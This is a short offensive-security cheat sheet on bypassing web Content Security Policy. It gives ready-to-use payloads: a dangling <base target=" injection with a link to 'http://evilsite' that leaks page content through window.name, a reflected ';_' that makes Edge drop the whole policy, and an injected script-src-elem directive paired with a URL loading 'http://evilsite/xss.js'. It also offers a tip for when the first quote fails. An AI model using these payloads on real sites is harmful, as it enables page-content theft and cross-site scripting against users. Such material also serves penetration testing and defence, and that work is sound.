# Content Security Policy

## Bypasses

It's possible to bypass a CSP like `default-src 'none'; base-uri 'none';` by exploiting an eventual dangling markup injection, setting a `<base>` tag with the attribute `target`having only the opening quote (dangling). The value of this attribute from the `<base>` tag sets the value for the `window.name` property **for every link in the page**.

An attacker could somehow make the user click on a `<a>`; being the `target` attribute for the `<base>` tag dangling, its value (so the `window.name`) will contain the HTML code following the dangling attribute until a closing quote is found, allowing to partially exfiltrate the page content. 

```html
<a href=http://evilsite>You must click me</a><base target="
```

Note: **if the double quote `"` does not work, try with a single quote `'`.**

Edge will drop the entire policy when it encounters invalid syntax; if some user controllable input gets reflected in the CSP, when using edge it's sufficient to inject some breaking characters such as `;_` in order to make the whole CSP be dropped.

```
https://vulnerablesite?values=etc&token=SOME_REFLECTED_VALUE;_
```

With Chrome/Firefox this is not possible; instead it's possible to overwrite `script-src` by injecting the `script-src-elem` directive which specifies which controls only script blocks and not also inline event handlers, differently from `script-src`.

```
http://vulnerablesite?x=%3Bscript-src-elem+*&y=%3Cscript+src=%22http://evilsite/xss.js%22%3E%3C/script%3E
```

Bypass `form-action` directive:
[CSP form-action Bypass with reflected XSS ](https://labs.detectify.com/ethical-hacking/content-security-policy-csp-bypassing-form-action-with-reflected-xss/)